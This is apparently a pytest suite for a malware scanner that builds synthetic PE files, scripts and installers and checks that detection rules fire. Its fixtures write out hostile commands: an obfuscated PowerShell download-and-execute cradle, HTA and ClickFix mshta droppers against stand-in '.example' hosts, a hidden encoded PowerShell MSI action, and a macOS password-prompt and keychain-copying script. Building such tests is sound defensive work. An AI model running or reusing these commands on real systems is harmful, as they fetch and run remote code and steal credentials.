"""Empirical adversarial proof suite for AegiScan v2.2.0 detection & Deep Lab upgrades.

Tests every new v2.2.0 capability end-to-end with 100% synthetic, harmless, spec-valid artifacts
(ZERO real malware, ZERO execution):
  1. PE Winsock import-by-ordinal resolution (ws2_32 #115/#23/#4) -> PE_ORDINAL_NETWORK_STEALTH + PE_CAP_REVERSE_SHELL_C2
  2. PE abnormal EntryPoint in trailing RWX section + embedded PE carved from .rsrc
  3. Unsigned DLL sideloading proxy export forwarder detection (PE_DLL_SIDELOAD_PROXY)
  4. Multi-byte repeating XOR (4-byte key 0xDEADBEEF) differential crib decoder + IOC extraction
  5. Embedded Base64 + Gzip payload carver inside PE .rdata + IOC extraction
  6. Static Cobalt Strike v4 Beacon TLV config carver (XOR 0x2E) + IOC extraction
  7. Obfuscated .bat caret & %var:~i,n% de-obfuscation + downstream PowerShell & IOC extraction
  8. Weaponized .hta, HTML/SVG smuggling (.svg), ClickFix LOLBin chain, and benign .svg control
  9. Malicious .msi OLE2 CustomAction static inspector + YARA-X rule
 10. New v2.2 YARA-X rules (LummaC2, Sliver, Havoc Demon, Linux LD_PRELOAD ELF, macOS AppleScript stealer)
 11. Deep Lab drag-and-drop /api/lab/upload endpoint + filename sanitization + temp cleanup
 12. flare-capa 10 BACKEND_PEFILE fallback cleanly succeeds on real Windows notepad.exe
"""

from __future__ import annotations

import base64
import gzip
import struct
from pathlib import Path
from typing import Optional

import pytest
from fastapi.testclient import TestClient

from aegisscan.analyzers.disasm_capa import run_deep_binary_analysis
from aegisscan.analyzers.yara_engine import compile_ruleset
from aegisscan.api import create_app
from aegisscan.engine import analyze_single_file
from aegisscan.models import RiskLevel, ScanConfig, ScanProfile


def _align(val: int, boundary: int) -> int:
    return (val + boundary - 1) & ~(boundary - 1)


def _build_pe64_advanced(
    text_code: bytes = b"\x31\xc0\xc3",
    rdata_extra: bytes = b"AegiScan v2.2 test binary\x00",
    imports: Optional[dict[str, list[str | int]]] = None,
    forwarded_exports: Optional[tuple[str, list[tuple[str, str]]]] = None,
    is_dll: bool = False,
    rwx_text: bool = False,
    ep_in_extra_section_index: Optional[int] = None,
    extra_sections: Optional[list[tuple[bytes, bytes, int]]] = None,
) -> bytes:
    """Build a spec-valid Windows x64 PE32+ supporting named/ordinal imports, forwarded exports, and custom EP."""
    if imports is None:
        imports = {"kernel32.dll": ["GetStdHandle", "WriteFile", "ExitProcess"]}

    text_vsize = max(len(text_code), 16)
    text_raw = text_code.ljust(_align(max(len(text_code), 0x200), 0x200), b"\x90")
    text_rva = 0x1000
    rdata_rva = _align(text_rva + max(text_vsize, len(text_raw)), 0x1000)

    rdata_buf = bytearray()
    import_dir_rva = 0
    import_dir_size = 0
    export_dir_rva = 0
    export_dir_size = 0

    if imports:
        num_dlls = len(imports)
        desc_table_size = (num_dlls + 1) * 20
        rdata_buf.extend(b"\x00" * desc_table_size)
        import_dir_rva = rdata_rva
        import_dir_size = desc_table_size

        for i, (dll_name, funcs) in enumerate(imports.items()):
            while len(rdata_buf) % 8 != 0:
                rdata_buf.append(0)
            int_off = len(rdata_buf)
            rdata_buf.extend(b"\x00" * ((len(funcs) + 1) * 8))

            iat_off = len(rdata_buf)
            rdata_buf.extend(b"\x00" * ((len(funcs) + 1) * 8))

            dll_name_off = len(rdata_buf)
            rdata_buf.extend(dll_name.encode("ascii") + b"\x00")

            for fi, fn in enumerate(funcs):
                if isinstance(fn, int):
                    # PE32+ import by ordinal: bit 63 set | ordinal
                    thunk_val = (1 << 63) | (fn & 0xFFFF)
                else:
                    if len(rdata_buf) % 2 != 0:
                        rdata_buf.append(0)
                    hn_off = len(rdata_buf)
                    rdata_buf.extend(struct.pack("<H", fi) + fn.encode("ascii") + b"\x00")
                    thunk_val = rdata_rva + hn_off
                struct.pack_into("<Q", rdata_buf, int_off + fi * 8, thunk_val)
                struct.pack_into("<Q", rdata_buf, iat_off + fi * 8, thunk_val)

            struct.pack_into(
                "<IIIII",
                rdata_buf,
                i * 20,
                rdata_rva + int_off,
                0,
                0,
                rdata_rva + dll_name_off,
                rdata_rva + iat_off,
            )

    if forwarded_exports:
        while len(rdata_buf) % 16 != 0:
            rdata_buf.append(0)
        exp_start = len(rdata_buf)
        dll_exp_name, exp_items = forwarded_exports
        n_exp = len(exp_items)
        # Reserve 40-byte IMAGE_EXPORT_DIRECTORY
        rdata_buf.extend(b"\x00" * 40)
        eat_off = len(rdata_buf)
        rdata_buf.extend(b"\x00" * (n_exp * 4))
        enpt_off = len(rdata_buf)
        rdata_buf.extend(b"\x00" * (n_exp * 4))
        eot_off = len(rdata_buf)
        rdata_buf.extend(b"\x00" * (n_exp * 2))

        dll_name_off = len(rdata_buf)
        rdata_buf.extend(dll_exp_name.encode("ascii") + b"\x00")

        for idx, (exp_name, fwd_target) in enumerate(exp_items):
            name_off = len(rdata_buf)
            rdata_buf.extend(exp_name.encode("ascii") + b"\x00")
            fwd_off = len(rdata_buf)
            rdata_buf.extend(fwd_target.encode("ascii") + b"\x00")
            struct.pack_into("<I", rdata_buf, eat_off + idx * 4, rdata_rva + fwd_off)
            struct.pack_into("<I", rdata_buf, enpt_off + idx * 4, rdata_rva + name_off)
            struct.pack_into("<H", rdata_buf, eot_off + idx * 2, idx)

        export_dir_rva = rdata_rva + exp_start
        export_dir_size = len(rdata_buf) - exp_start
        # IMAGE_EXPORT_DIRECTORY: Characteristics, TimeDateStamp, Major, Minor, Name, Base,
        # NumberOfFunctions, NumberOfNames, AddressOfFunctions, AddressOfNames, AddressOfNameOrdinals
        struct.pack_into(
            "<IIHHIIIIIII",
            rdata_buf,
            exp_start,
            0,
            1748736000,
            0,
            0,
            rdata_rva + dll_name_off,
            1,
            n_exp,
            n_exp,
            rdata_rva + eat_off,
            rdata_rva + enpt_off,
            rdata_rva + eot_off,
        )

    while len(rdata_buf) % 16 != 0:
        rdata_buf.append(0)
    rdata_buf.extend(rdata_extra)
    rdata_vsize = max(len(rdata_buf), 16)
    rdata_raw = bytes(rdata_buf).ljust(_align(max(len(rdata_buf), 0x200), 0x200), b"\x00")

    sections: list[tuple[bytes, bytes, int, int]] = [
        (b".text", text_raw, text_vsize, 0xE0000020 if rwx_text else 0x60000020),
        (b".rdata", rdata_raw, rdata_vsize, 0x40000040),
    ]
    if extra_sections:
        for s_name, s_data, s_chars in extra_sections:
            s_vsize = max(len(s_data), 16)
            s_raw = s_data.ljust(_align(max(len(s_data), 0x200), 0x200), b"\x00")
            sections.append((s_name, s_raw, s_vsize, s_chars))

    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    pe_sig = b"PE\x00\x00"
    characteristics = 0x2022 if is_dll else 0x0022
    coff = struct.pack("<HHIIIHH", 0x8664, len(sections), 1748736000, 0, 0, 0xF0, characteristics)

    hdr_size = 0x400
    cur_rva = 0x1000
    cur_raw = hdr_size
    sec_headers = bytearray()
    sec_rvas: list[int] = []
    for s_name, s_raw, s_vsize, s_chars in sections:
        sec_rvas.append(cur_rva)
        sec_headers.extend(
            struct.pack(
                "<8sIIIIIIHHI",
                s_name[:8].ljust(8, b"\x00"),
                s_vsize,
                cur_rva,
                len(s_raw),
                cur_raw,
                0,
                0,
                0,
                0,
                s_chars,
            )
        )
        cur_rva = _align(cur_rva + max(s_vsize, len(s_raw)), 0x1000)
        cur_raw += len(s_raw)

    size_of_image = cur_rva
    ep_rva = text_rva
    if ep_in_extra_section_index is not None:
        ep_rva = sec_rvas[2 + ep_in_extra_section_index]

    opt = bytearray()
    opt.extend(
        struct.pack(
            "<HBBIIIIIQIIHHHHHHIIIIHHQQQQII",
            0x020B,         # PE32+
            14, 0,
            len(text_raw),
            len(rdata_raw),
            0,
            ep_rva,         # AddressOfEntryPoint
            text_rva,       # BaseOfCode
            0x140000000,    # ImageBase
            0x1000,
            0x200,
            6, 0, 0, 0, 6, 0,
            0,
            size_of_image,
            hdr_size,
            0,
            3,              # CUI
            0x8160,
            0x100000, 0x1000, 0x100000, 0x1000,
            0,
            16,
        )
    )
    # 16 Data Directories: 0=Export, 1=Import
    for dd_idx in range(16):
        if dd_idx == 0 and export_dir_rva:
            opt.extend(struct.pack("<II", export_dir_rva, export_dir_size))
        elif dd_idx == 1 and import_dir_rva:
            opt.extend(struct.pack("<II", import_dir_rva, import_dir_size))
        else:
            opt.extend(struct.pack("<II", 0, 0))
    assert len(opt) == 0xF0

    headers = bytes(dos) + pe_sig + coff + bytes(opt) + bytes(sec_headers)
    assert len(headers) <= hdr_size
    out = bytearray(headers.ljust(hdr_size, b"\x00"))
    for _s_name, s_raw, _s_vsize, _s_chars in sections:
        out.extend(s_raw)
    return bytes(out)


@pytest.fixture(scope="module")
def compiled_rules():
    bundle = compile_ruleset()
    assert bundle.compile_errors == [], f"YARA-X compile errors: {bundle.compile_errors}"
    assert bundle.total_rules >= 50
    return bundle.rules


def _scan(path: Path, rules, profile: ScanProfile = ScanProfile.BALANCED):
    cfg = ScanConfig(target_path=str(path), profile=profile, verify_signatures=False)
    return analyze_single_file(str(path), config=cfg, yara_rules=rules)


def test_pe_ws2_ordinal_import_stealth_and_reverse_shell(tmp_path: Path, compiled_rules) -> None:
    """PE importing Winsock strictly via ws2_32 ordinals (#115, #23, #4, #19) triggers BOTH ordinal stealth & reverse-shell cluster."""
    pe_bytes = _build_pe64_advanced(
        imports={
            "ws2_32.dll": [115, 23, 4, 19],  # WSAStartup, socket, connect, send
            "kernel32.dll": ["CreateProcessW", "CreatePipe", "ExitProcess"],
        },
        rdata_extra=b"cmd.exe\x00",
    )
    sample = tmp_path / "stealth_ordinal_shell.exe"
    sample.write_bytes(pe_bytes)
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert "PE_ORDINAL_NETWORK_STEALTH" in rule_ids
    assert "PE_CAP_REVERSE_SHELL_C2" in rule_ids
    assert res.risk_score >= 60
    resolved = res.metadata.get("pe", {}).get("resolved_ws2_ordinals", [])
    assert any("WSAStartup" in r for r in resolved)
    assert any("connect" in r for r in resolved)


def test_pe_suspicious_entrypoint_and_rsrc_embedded_pe(tmp_path: Path, compiled_rules) -> None:
    """PE with EP in trailing RWX section + embedded secondary PE hidden inside .rsrc triggers both detectors."""
    inner_pe = _build_pe64_advanced(rdata_extra=b"InnerEmbeddedStage2\x00")
    outer_pe = _build_pe64_advanced(
        extra_sections=[
            (b".rsrc", b"\x00" * 32 + inner_pe, 0x40000040),
            (b".stub", b"\x90\x90\x31\xc0\xc3", 0xE0000020),
        ],
        ep_in_extra_section_index=1,  # EP in trailing .stub section
    )
    sample = tmp_path / "dropper_ep_rsrc.exe"
    sample.write_bytes(outer_pe)
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert "PE_SUSPICIOUS_ENTRYPOINT" in rule_ids
    assert "PE_RSRC_EMBEDDED_PE" in rule_ids


def test_pe_unsigned_dll_sideloading_proxy(tmp_path: Path, compiled_rules) -> None:
    """Unsigned DLL forwarding exports to System32 version.dll while importing VirtualAlloc/CreateThread triggers PE_DLL_SIDELOAD_PROXY."""
    dll_bytes = _build_pe64_advanced(
        is_dll=True,
        imports={"kernel32.dll": ["VirtualAlloc", "CreateThread", "LoadLibraryW"]},
        forwarded_exports=(
            "version.dll",
            [
                ("GetFileVersionInfoA", r"C:\Windows\System32\version.GetFileVersionInfoA"),
                ("GetFileVersionInfoW", r"C:\Windows\System32\version.GetFileVersionInfoW"),
                ("GetFileVersionInfoSizeA", r"C:\Windows\System32\version.GetFileVersionInfoSizeA"),
                ("VerQueryValueW", r"C:\Windows\System32\version.VerQueryValueW"),
            ],
        ),
    )
    sample = tmp_path / "version.dll"
    sample.write_bytes(dll_bytes)
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert "PE_DLL_SIDELOAD_PROXY" in rule_ids
    assert res.risk_score >= 45


def test_evasion_multibyte_repeating_xor_key_recovery(tmp_path: Path, compiled_rules) -> None:
    """4-byte repeating XOR key (0xDEADBEEF) hiding VirtualAllocEx + C2 URL is recovered without plaintext hints."""
    key = bytes.fromhex("deadbeef")
    secret = b"VirtualAllocEx https://mbxor-c2.example/beacon WriteProcessMemory\x00"
    enc = bytes(secret[i] ^ key[i % len(key)] for i in range(len(secret)))
    pe_bytes = _build_pe64_advanced(rdata_extra=b"\x00" * 16 + enc + b"\x00" * 16)
    assert b"VirtualAllocEx" not in pe_bytes
    assert b"mbxor-c2.example" not in pe_bytes

    sample = tmp_path / "multibyte_xor_loader.exe"
    sample.write_bytes(pe_bytes)
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert "EVASION_MULTIBYTE_XOR_PAYLOAD" in rule_ids
    mb_hits = res.metadata.get("evasion", {}).get("multibyte_xor_decoded", [])
    assert mb_hits and mb_hits[0]["key_length"] == 4
    assert mb_hits[0]["key_hex"] == "deadbeef"
    assert any("mbxor-c2[.]example" in ioc.value_defanged for ioc in res.iocs)


def test_evasion_embedded_base64_gzip_carver(tmp_path: Path, compiled_rules) -> None:
    """Base64+Gzip hidden payload inside PE .rdata is decompressed statically and extracts defanged C2 URL."""
    hidden = b"powershell.exe -w hidden Invoke-Expression https://b64gzip-stage.example/payload.ps1"
    b64_blob = base64.b64encode(gzip.compress(hidden))
    pe_bytes = _build_pe64_advanced(rdata_extra=b"\x00" + b64_blob + b"\x00")
    assert b"b64gzip-stage.example" not in pe_bytes

    sample = tmp_path / "b64_gzip_stager.exe"
    sample.write_bytes(pe_bytes)
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert "EVASION_EMBEDDED_BASE64_PAYLOAD" in rule_ids
    b64_meta = res.metadata.get("evasion", {}).get("base64_decoded_payloads", [])
    assert b64_meta and b64_meta[0]["gzip_compressed"] is True
    assert any("b64gzip-stage[.]example" in ioc.value_defanged for ioc in res.iocs)


def test_evasion_cobalt_strike_v4_beacon_config_carver(tmp_path: Path, compiled_rules) -> None:
    """XOR-0x2E Cobalt Strike v4 TLV Beacon config is carved with exact port, sleep, watermark, and C2 IOC."""
    c2_raw = b"cs-c2.lab.example,/submit.php\x00"
    tlv = bytearray()
    tlv += struct.pack(">HHHH", 1, 1, 2, 8)                      # BeaconType = 8 (HTTPS)
    tlv += struct.pack(">HHHH", 2, 1, 2, 443)                    # Port = 443
    tlv += struct.pack(">HHHI", 3, 2, 4, 60000)                  # Sleep = 60000 ms
    tlv += struct.pack(">HHH", 8, 3, len(c2_raw)) + c2_raw       # C2 Server
    tlv += struct.pack(">HHHI", 37, 2, 4, 305419896)             # Watermark
    tlv += b"\x00\x00\x00\x00\x00\x00"
    xored_tlv = bytes(b ^ 0x2E for b in tlv)

    pe_bytes = _build_pe64_advanced(rdata_extra=b"\x2e" * 16 + xored_tlv + b"\x2e" * 16)
    assert b"cs-c2.lab.example" not in pe_bytes

    sample = tmp_path / "beacon_v4_sim.exe"
    sample.write_bytes(pe_bytes)
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert "EVASION_COBALT_STRIKE_CONFIG" in rule_ids
    cs = res.metadata.get("evasion", {}).get("cobalt_strike_config", {})
    assert cs["version"] == "v4"
    assert cs["port"] == 443
    assert cs["sleep_ms"] == 60000
    assert cs["watermark"] == 305419896
    assert "cs-c2.lab.example" in cs["c2_server"]
    assert res.risk_level == RiskLevel.CRITICAL
    assert any("cs-c2[.]lab[.]example" in ioc.value_defanged for ioc in res.iocs)


def test_batch_deobfuscation_caret_and_var_slicing(tmp_path: Path, compiled_rules) -> None:
    """Heavily obfuscated .bat with caret escaping and %var:~i,n% slicing is statically reconstructed."""
    bat = (
        "@echo off\n"
        "set m=pXoXwXeXrXsXhXeXlXl\n"
        "set d=DownloadString\n"
        "%m:~0,1%%m:~2,1%%m:~4,1%%m:~6,1%%m:~8,1%%m:~10,1%%m:~12,1%%m:~14,1%%m:~16,1%%m:~18,1% "
        "-w h^i^d^d^e^n -ep b^y^p^a^s^s I^E^X (New-Object Net.WebClient).%d%('https://bat-lure.example/s.ps1')\n"
    )
    sample = tmp_path / "invoice_update.bat"
    sample.write_text(bat, encoding="utf-8")
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert "SCRIPT_BAT_OBFUSCATION" in rule_ids
    assert "SCRIPT_PS_DOWNLOAD_EXEC" in rule_ids
    assert "YARA_Aegis_PS_Download_And_Execute_Cradle" in rule_ids
    assert res.risk_level in (RiskLevel.HIGH, RiskLevel.CRITICAL)
    assert any("bat-lure[.]example" in ioc.value_defanged for ioc in res.iocs)


def test_hta_svg_smuggling_clickfix_and_benign_svg_control(tmp_path: Path, compiled_rules) -> None:
    """Weaponized .hta, .svg smuggling, and ClickFix .cmd score HIGH/CRITICAL; benign .svg scores 0 CLEAN."""
    hta = tmp_path / "doc_viewer.hta"
    hta.write_text(
        '<html><head><HTA:APPLICATION WINDOWSTATE="minimize"/><script language="JScript">'
        'var s = new ActiveXObject("WScript.Shell"); s.Run("powershell.exe -w hidden https://hta-drop.example/p.ps1", 0);'
        '</script></head></html>',
        encoding="utf-8",
    )
    res_hta = _scan(hta, compiled_rules)
    hta_ids = {f.rule_id for f in res_hta.findings}
    assert "SCRIPT_HTA_MALICIOUS_DROPPER" in hta_ids
    assert "YARA_Aegis_Lure_HTA_Script_Dropper" in hta_ids
    assert res_hta.risk_level == RiskLevel.CRITICAL

    svg_evil = tmp_path / "receipt_scan.svg"
    svg_evil.write_text(
        '<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA['
        'var raw = atob("TVqQAAMAAAAEAAAA"); var arr = new Uint8Array(raw.length);'
        'var b = new Blob([arr], {type:"application/octet-stream"}); var u = URL.createObjectURL(b);'
        ']]></script></svg>',
        encoding="utf-8",
    )
    res_svg = _scan(svg_evil, compiled_rules)
    svg_ids = {f.rule_id for f in res_svg.findings}
    assert "SCRIPT_HTML_SVG_SMUGGLING" in svg_ids
    assert "YARA_Aegis_Lure_HTML_SVG_Smuggling" in svg_ids
    assert res_svg.risk_score >= 70

    clickfix = tmp_path / "captcha_fix.cmd"
    clickfix.write_text(
        'cmd.exe /c curl -s https://clickfix-lure.example/verify.hta | mshta.exe https://clickfix-lure.example/verify.hta\n',
        encoding="utf-8",
    )
    res_cf = _scan(clickfix, compiled_rules)
    assert "SCRIPT_CLICKFIX_LOLBIN_CHAIN" in {f.rule_id for f in res_cf.findings}

    # Benign SVG icon control -> 0 / CLEAN
    svg_clean = tmp_path / "logo.svg"
    svg_clean.write_text(
        '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24">'
        '<circle cx="12" cy="12" r="10" fill="#00E5FF"/></svg>',
        encoding="utf-8",
    )
    res_clean = _scan(svg_clean, compiled_rules)
    assert res_clean.risk_score == 0
    assert res_clean.risk_level == RiskLevel.CLEAN


def test_msi_malicious_custom_action(tmp_path: Path, compiled_rules) -> None:
    """Trojanized .msi OLE2 container with CustomAction + hidden PowerShell triggers MSI & YARA detectors."""
    ole_header = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 56
    payload = (
        ole_header
        + b"CustomAction\x00RunStage\x00"
        + b"powershell.exe -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=\x00"
    )
    sample = tmp_path / "trojan_installer.msi"
    sample.write_bytes(payload)
    res = _scan(sample, compiled_rules)
    rule_ids = {f.rule_id for f in res.findings}

    assert res.magic_type == "application/x-msi"
    assert "MSI_MALICIOUS_CUSTOM_ACTION" in rule_ids
    assert "YARA_Aegis_Lure_MSI_Malicious_CustomAction" in rule_ids
    assert res.risk_level == RiskLevel.CRITICAL


def test_v22_modern_yara_rules(tmp_path: Path, compiled_rules) -> None:
    """Prove new v2.2 YARA-X rules detect LummaC2, Sliver, Havoc Demon, Linux LD_PRELOAD ELF, and macOS stealer."""
    lumma = tmp_path / "lumma_sim.exe"
    lumma.write_bytes(
        _build_pe64_advanced(
            rdata_extra=b"act=life&lid=abc123\x00Local State\x00Login Data\x00nkbihfbeogaeaoehlefnkodbefgpgknn\x00System.txt\x00"
        )
    )
    assert "YARA_Aegis_Stealer_LummaC2_Markers" in {f.rule_id for f in _scan(lumma, compiled_rules).findings}

    sliver = tmp_path / "sliver_sim.bin"
    sliver.write_bytes(b"github.com/bishopfox/sliver/implant/sliver/transports\x00sliverpb\x00")
    assert "YARA_Aegis_C2_Sliver_Implant_Markers" in {f.rule_id for f in _scan(sliver, compiled_rules).findings}

    havoc = tmp_path / "havoc_sim.exe"
    havoc.write_bytes(_build_pe64_advanced(rdata_extra=b"DEMON_MAGIC_VALUE\x00EkkoObf\x00DemonMain\x00"))
    assert "YARA_Aegis_C2_Havoc_Demon_Agent" in {f.rule_id for f in _scan(havoc, compiled_rules).findings}

    elf_rk = tmp_path / "libhook.so"
    elf_rk.write_bytes(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56 + b"/etc/ld.so.preload\x00dlsym\x00getdents\x00")
    assert "YARA_Aegis_Linux_LD_PRELOAD_Rootkit" in {f.rule_id for f in _scan(elf_rk, compiled_rules).findings}

    mac_stealer = tmp_path / "update.sh"
    mac_stealer.write_text(
        '#!/bin/sh\nosascript -e \'display dialog "Password required" default answer "" with hidden answer\'\n'
        'cp ~/Library/Keychains/login.keychain-db /tmp/out\n',
        encoding="utf-8",
    )
    assert "YARA_Aegis_MacOS_AppleScript_InfoStealer" in {f.rule_id for f in _scan(mac_stealer, compiled_rules).findings}


def test_deep_lab_upload_endpoint_and_path_sanitization(tmp_path: Path) -> None:
    """POST /api/lab/upload analyzes uploaded sample read-only, sanitizes filename, and leaks no temp path."""
    app = create_app(db_path=tmp_path / "lab.db")
    client = TestClient(app)

    hta_bytes = (
        b'<html><HTA:APPLICATION/><script>new ActiveXObject("WScript.Shell").Run("powershell.exe https://up.example/x")</script></html>'
    )
    resp = client.post(
        "/api/lab/upload?filename=../../evil_drop.hta&run_emulation=false&run_disasm_capa=false&run_defender=false",
        content=hta_bytes,
    )
    assert resp.status_code == 200
    data = resp.json()
    assert data["file_name"] == "evil_drop.hta"
    assert data["file_path"] == "uploaded://evil_drop.hta"
    assert "aegiscan_lab_" not in data["file_path"]
    assert data["risk_level"] == "critical"
    assert any(f["rule_id"] == "SCRIPT_HTA_MALICIOUS_DROPPER" for f in data["findings"])

    # Also verify dragging-and-dropping a PE binary with run_disasm_capa=true releases all Windows
    # file handles (vivisect PE.PE / capa PefileFeatureExtractor) cleanly before temp dir cleanup!
    pe_bytes = _build_pe64_advanced(rdata_extra=b"hello_pe_upload_test\x00")
    resp_pe = client.post(
        "/api/lab/upload?filename=sample_pe.exe&run_emulation=false&run_disasm_capa=true&run_defender=false",
        content=pe_bytes,
    )
    assert resp_pe.status_code == 200
    pe_data = resp_pe.json()
    assert pe_data["file_name"] == "sample_pe.exe"
    assert pe_data["metadata"]["deep_analysis"]["disassembly"]["available"] is True


def test_capa10_pefile_fallback_on_windows_notepad() -> None:
    """Verify flare-capa 10 BACKEND_PEFILE fallback runs cleanly on notepad.exe without extractor errors."""
    notepad = Path(r"C:\Windows\System32\notepad.exe")
    if not notepad.is_file():
        pytest.skip("Windows notepad.exe not present")

    deep = run_deep_binary_analysis(notepad)
    capa_meta = deep.get("capa", {})
    err_str = str(capa_meta.get("error") or "")
    assert "PefileFeatureExtract can only be used" not in err_str
    assert deep.get("disassembly", {}).get("available") is True
